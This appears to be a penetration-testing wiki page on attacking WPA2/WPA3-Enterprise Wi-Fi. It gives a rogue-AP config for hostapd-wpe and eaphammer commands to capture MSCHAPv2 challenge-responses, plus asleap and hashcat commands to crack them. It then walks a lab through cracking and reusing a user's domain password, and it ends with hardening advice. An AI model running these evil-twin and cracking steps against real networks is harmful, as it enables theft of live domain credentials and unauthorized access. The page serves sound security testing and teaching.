# Enterprise WPA Attacks (EAP)

Attacking WPA2/WPA3-Enterprise networks means abusing the 802.1X authentication exchange and its EAP methods rather than cracking a shared pre-shared key.

## Overview

Unlike WPA2-Personal, which authenticates every device with one shared PSK, WPA2/WPA3-Enterprise authenticates each user individually against a backend **RADIUS** server using the **802.1X** framework. Credentials (usually a username and password, sometimes a certificate) are carried inside **EAP (Extensible Authentication Protocol)** messages tunnelled over the air.

Because there is no single crackable key, the attack surface shifts to the EAP method in use and to how strictly clients validate the server's identity. The most common real-world weakness is a rogue access point that impersonates the corporate SSID, tricks a client into completing an EAP handshake, and captures a crackable **MSCHAPv2** challenge-response.

---

## Theory

### The 802.1X players

| Role | Component | Function |
|---|---|---|
| Supplicant | Client device | Presents user credentials |
| Authenticator | Access point / switch | Relays EAP frames, blocks traffic until auth passes |
| Authentication Server | RADIUS (e.g. FreeRADIUS) | Validates credentials, returns Accept/Reject |

The AP never sees the plaintext password. It forwards EAP messages between the supplicant and the RADIUS server and enforces the final decision.

### EAP methods vs exposure

Most enterprise deployments use a *tunnelled* EAP method: an outer TLS tunnel protects an inner authentication exchange. The security of the whole system depends on the inner method **and** on the client validating the server certificate before sending inner credentials.

| EAP Method | Inner Auth | Server Cert | Credentials Exposed if Rogue AP | Exposure |
|---|---|---|---|---|
| EAP-MD5 | Challenge/response | None | Full hash, offline crackable | Very High |
| PEAP (MSCHAPv2) | MSCHAPv2 in TLS | Required (often unvalidated) | MSCHAPv2 challenge-response | High |
| EAP-TTLS (PAP) | PAP in TLS | Required (often unvalidated) | Cleartext password | Critical |
| EAP-TTLS (MSCHAPv2) | MSCHAPv2 in TLS | Required (often unvalidated) | MSCHAPv2 challenge-response | High |
| EAP-FAST | MSCHAPv2 in PAC/TLS | PAC or cert | MSCHAPv2 (if anonymous PAC provisioning) | Medium/High |
| EAP-TLS | Mutual certificates | Required (mutual) | None (no password) | Low |

> Key takeaway: PEAP and EAP-TTLS are only as strong as the client's certificate validation. EAP-TLS uses client certificates and has no password to steal, making it the recommended method.

### The MSCHAPv2 weakness

MSCHAPv2 derives its response from the user's NT hash using three DES operations keyed by the 16-byte NT hash. The DES weakness (Moxie Marlinspike / David Hulton, 2012) means the entire 2^56 keyspace of the third DES key can be brute-forced with tools like `asleap` or offline with `hashcat`. Once an attacker has a `challenge:response` pair, cracking the password reduces to a single DES brute-force plus a dictionary/mask attack on the NT hash — regardless of password length in the DES sense, though a strong password still resists the final dictionary stage.

---

## How It Works

A rogue-AP EAP attack proceeds as follows:

1. Stand up a fake AP broadcasting the corporate SSID (e.g. `CORP-WIFI`) with a RADIUS impersonator such as `hostapd-wpe`.
2. A client whose profile does not validate the server certificate (or whose user clicks "trust") begins the EAP exchange.
3. The client sends its outer identity, then negotiates the TLS tunnel with the attacker's self-signed certificate.
4. Inside the tunnel the client performs MSCHAPv2, sending the username and a challenge-response derived from the NT hash.
5. `hostapd-wpe` logs the username, the server challenge, the peer challenge, and the response.
6. The attacker cracks the response offline with `asleap` or `hashcat -m 5500` to recover the password.

The single point of failure is **server certificate validation**. If the supplicant is configured to verify the RADIUS server's CA and common name, the TLS handshake with the rogue server fails and no inner credentials are ever sent.

---

## Commands

### Capture EAP identities and challenge-response with hostapd-wpe

```conf
# /etc/hostapd-wpe/hostapd-wpe.conf (excerpt)
interface=wlan0
ssid=CORP-WIFI
hw_mode=g
channel=6
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
```

```bash
# Launch the rogue enterprise AP / RADIUS impersonator
hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
```

> On a successful capture hostapd-wpe prints the username, challenge, response, and a ready-to-crack `asleap`/`hashcat` line to stdout and to `hostapd-wpe.log`.

### Crack the captured MSCHAPv2 with asleap

```bash
asleap -C <server_challenge> -R <client_response> -W /usr/share/wordlists/rockyou.txt
```

### Crack with hashcat (mode 5500 = NetNTLMv1 / MSCHAPv2)

```bash
# Hash format: username::::response:challenge
hashcat -m 5500 -a 0 captured_mschapv2.hash /usr/share/wordlists/rockyou.txt
```

### Alternative rogue-AP framework: eaphammer

```bash
# Generate a certificate, then run the credential-stealing AP
eaphammer --cert-wizard
eaphammer -i wlan0 --channel 6 --auth wpa-eap --essid CORP-WIFI --creds
```

---

## Example / Lab Walkthrough

> Scenario: assess `CORP-WIFI`, a WPA2-Enterprise SSID using PEAP-MSCHAPv2.

1. Identify the target and confirm it is Enterprise (not PSK):

```bash
airodump-ng wlan0mon
```

```text
BSSID              CH  ENC   AUTH  ESSID
AA:BB:CC:11:22:33  6   WPA2  MGT   CORP-WIFI
```

> `AUTH MGT` (management) indicates 802.1X / Enterprise rather than `PSK`.

2. Generate a rogue certificate and launch the credential harvester:

```bash
eaphammer --cert-wizard
eaphammer -i wlan0 --channel 6 --auth wpa-eap --essid CORP-WIFI --creds
```

3. A test client with lax cert validation connects; eaphammer logs:

```text
username: jsmith
challenge: 1a2b3c4d5e6f7a8b
response: 9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c5b4a3928
```

4. Crack the response offline:

```bash
hashcat -m 5500 -a 0 jsmith.hash /usr/share/wordlists/rockyou.txt
```

```text
9f8e...3928:Winter2025!
```

5. Reuse `jsmith:Winter2025!` — these are domain credentials, so they typically unlock VPN, mail, and internal services, not just Wi-Fi.

---

## Best Practices (for testers and defenders)

- Prefer **EAP-TLS** with client certificates — there is no password to phish or crack.
- Enforce **server certificate validation** on every supplicant (pin the CA and RADIUS server common name); this single control defeats the rogue-AP attack.
- Never use EAP-TTLS/PAP — it hands the cleartext password to any rogue server.
- Deploy managed device profiles (MDM/GPO) so users cannot manually accept an untrusted certificate.
- Rotate and monitor for credential reuse; treat harvested Wi-Fi creds as full domain creds.

---

## Security Considerations

- Rogue-AP EAP attacks are noisy and may trigger a [WIDS/WIPS](Wireless-Intrusion-Detection-Systems.md); confirm scope allows evil-twin activity.
- Harvested credentials are live domain credentials — handle, store, and report them as sensitive evidence.
- Deauthentication used to force clients onto the rogue AP can disrupt production; get explicit authorization.
- WPA3-Enterprise (192-bit mode) still relies on the same EAP methods, so the certificate-validation weakness persists unless EAP-TLS is used.

---

## Troubleshooting

| Symptom | Likely Cause | Fix |
|---|---|---|
| Clients never associate | Wrong channel or weak signal | Match the real AP's channel; boost TX power / antenna |
| TLS handshake fails, no creds | Client validates server cert | Expected against hardened clients; try a targeted user or different SSID |
| hostapd-wpe exits immediately | Interface not in AP mode or in use | `airmon-ng check kill`, verify driver AP support |
| hashcat rejects the hash | Wrong format for mode 5500 | Reformat as `user::::response:challenge` |
| asleap finds nothing | Password not in wordlist | Use a larger list or `hashcat` mask attack |

---

## References

- IEEE 802.1X-2020 — Port-Based Network Access Control
- RFC 3748 — Extensible Authentication Protocol (EAP)
- Marlinspike & Hulton (2012) — "Divide and Conquer: Cracking MS-CHAPv2"
- hostapd-wpe project documentation
- eaphammer project documentation

## Related
- [Enterprise Wireless Security & Reporting](Readme.md) — parent module MOC
- [EAP-Methods](EAP-Methods.md) — PEAP, EAP-TLS, EAP-TTLS, and MSCHAPv2 compared, and where each is exploitable
- [RADIUS-Server-Assessment](RADIUS-Server-Assessment.md) — the backend server that these attacks impersonate and target
- [FreeRADIUS](FreeRADIUS.md) — build a lab back end and run a rogue-RADIUS credential-capture attack
- [Wireless-Authentication](../Wireless-Encryption-and-Authentication/Wireless-Authentication.md) — 802.1X and EAP authentication background
- [Hostapd](../Wireless-MITM-and-Rogue-Access-Points/Hostapd.md) — the base AP daemon behind hostapd-wpe
- [Credential-Harvesting](../Wireless-MITM-and-Rogue-Access-Points/Credential-Harvesting.md) — what to do with captured EAP identities and hashes
- [Wireless-Intrusion-Detection-Systems](Wireless-Intrusion-Detection-Systems.md) — how rogue-AP activity may be detected
- [WPA3-Concepts](../Wireless-Encryption-and-Authentication/WPA3-Concepts.md) — WPA3-Enterprise still depends on these EAP methods
- [Wireless-Hardening-Best-Practices](Wireless-Hardening-Best-Practices.md) — defences that neutralise EAP attacks
- [Real-Life-Wi-Fi-Penetration-Testing-Scenario](Real-Life-Wi-Fi-Penetration-Testing-Scenario.md) — end-to-end engagement context
- [Penetration-Test-Reporting-and-Remediation](Penetration-Test-Reporting-and-Remediation.md) — reporting captured-credential findings
